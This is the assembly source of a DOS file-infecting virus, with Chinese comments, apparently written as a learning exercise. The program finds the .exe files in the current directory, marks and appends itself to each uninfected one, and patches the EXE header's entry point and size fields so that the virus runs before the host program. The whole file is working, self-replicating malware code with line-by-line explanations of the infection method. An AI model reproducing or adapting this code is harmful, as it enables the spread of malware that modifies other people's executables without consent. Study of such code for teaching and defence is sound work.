;将data定义在code段内部，使得整个程序只有代码段
code segment
    assume cs:code
start:
    jmp begin
    flag dw 0727h
    nm db "virus.exe",'$'
begin:
    mov ax,cs
    mov ds,ax ;由于整个程序只有代码段，故将cs赋值给ds便于之后访问，这样之后所有的寻址都是在代码段内的偏移量

    call infect

    cmp bp,0
    jnz origin
    mov ah,4ch
    int 21h
origin:
    mov ax,4200h ;移动指针到文件头
    xor cx,cx
    xor dx,dx
    int 21h

    mov ah,3fh ;读文件头
    mov cx,30h ;读取字节数
    lea dx,[bp+offset head]
    mov si,dx
    int 21h

    push cs ;将原程序的cs和原ip入栈
    mov ax,word ptr [si+02eh]
    push ax
    retf  ;先弹出一个字到ip，再弹出一个字到cs

infect proc
    call first  ;调用call时会将程序当前地址入栈，这样之后可通过pop将infect的起始地址保存在bp
first:
    pop bp
    sub bp,offset first
    lea dx,[bp+offset string]
    mov ah,09h           ;输出标志字符串，表明自身病毒身份
    int 21h

    lea dx,[bp+offset dta] ;设置dta的地址，之后4e、4f号指令查找到的文件的信息会存在dta中
    mov ah,1ah
    int 21h

    lea dx,[bp+offset filename]  ;查找第一个exe文件
    mov cx,0
    mov ah,4eh
    int 21h
    jnc spread;若int 21h中断执行成功CF=0否则CF=1
	ret

spread:
    lea dx,[bp+offset dta]  ;查找到的文件信息存在dta里
    add dx,1eh  ;文件名的信息存储在dta的第30个字节

    mov ax,3d02h ;打开文件
    int 21h

    mov bx,ax   ;调用3d02指令成功后文件代号（句柄）存在ax中，使用bx存放文件句柄,之后的42号指令需要使用
    
    mov ax,4200h   ;移动指针到文件头
    xor cx,cx
    xor dx,dx
    int 21h

    mov ah,3fh   ;读取文件的文件头部分
    mov cx,30h   ;读取的字节数   
    lea dx,[bp+offset head] ;读取到的文件头信息存到head
    mov si,dx               ;将head存在si中
    int 21h

    cmp word ptr [si],5a4dh ;检查文件是不是exe文件
    jnz nextfile            ;如果不是，查找下一个文件

    cmp word ptr [si+2ah],1234h ;检查是否已被感染
    je nextfile                 ;如果是，查找下一个文件

    ;经过上面两次判断，判断该文件为未被感染的exe文件，下面将病毒写入该文件
    mov word ptr [si+2ah],1234h      ;为感染的文件设置标志位，为避免影响文件头的其他重要信息，将标志设置在从28h开始的保留字部分，
                                     ;正常的exe文件保留字部分都为0000，这里将感染后文件的head：002a字节改为1234h

    mov ax,word ptr [si+014h] ;保存原程序入口IP，以在病毒文件执行完后跳回到原程序
    mov word ptr [si+02eh],ax  ;储存到表示addressoAddressOfNewExeHeader的字段中

    xor cx,cx ;将指针移动到文件
    xor dx,dx
    mov ax,4202h ;02表示从文件尾开始位移
    int 21h

    push ax
    sub ax,200h          ;此时ax表示指针位置，即文件尾位置，第一个段即数据段开始的位置（相当于head的长度）为200h，故减去200h得到原文件从第一个数据段开始的长度
    mov cx,ax          
    mov ax,[si+16h]       ;CS的相对偏移地址
    mov dx,10h
    mul dx               ;乘以16相当于十六进制左移一位，模仿实模式寻址的计算方法得到cs的起始地址
    sub cx,ax            ;在exe文件结构中代码段末尾即为文件末尾，故相减后cx的值为代码段末尾相对代码段的偏移量
    mov word ptr [si+14h],cx  ;修改程序入口，使exe文件先执行位于原文件末尾后的virus部分
    pop ax
    
    ;将整个virus代码写入原文件尾
    lea dx,[bp+offset start] 
    lea cx,[bp+offset fi]
    sub cx,dx   ;计算得到病毒长度
    mov ah,40h
    int 21h

    ;重新计算文件长度
    mov ax,4202h     ;移动指针到文件末
    xor cx,cx
    xor dx,dx
    int 21h    
    mov cx,200h
    div cx
    inc ax        ;计算扇区数量
    mov word ptr [si+2],dx  ;最后一个扇区的大小
    mov word ptr [si+4],ax  ;扇区数量
    
    ;注意之前所有的操作的都是在本程序的head数据单元里进行操作，而非直接在目标文件操作，下面将写入病毒后的head写入目标文件
    mov ax,4200h  ;移动指针到文件头
    xor cx,cx
    xor dx,dx
    int 21h
    mov ah,40h
    mov dx,si     ;head位置
    mov cx,30h    ;写入字节数
    int 21h

nextfile:
    mov ah,3eh ;关闭上一个文件
    int 21h

    mov ah,4fh ;查找下一个文件
    int 21h
    jc return
    jmp spread

return:
    ret
    infect endp

data:  ;定义在code的头部位置会报错
    filename db "*.exe",0
    dta db 02bh dup(0)
    string db "This is a virus",13,10,"$"
    head db 30h dup(0)

fi:
code ends
end start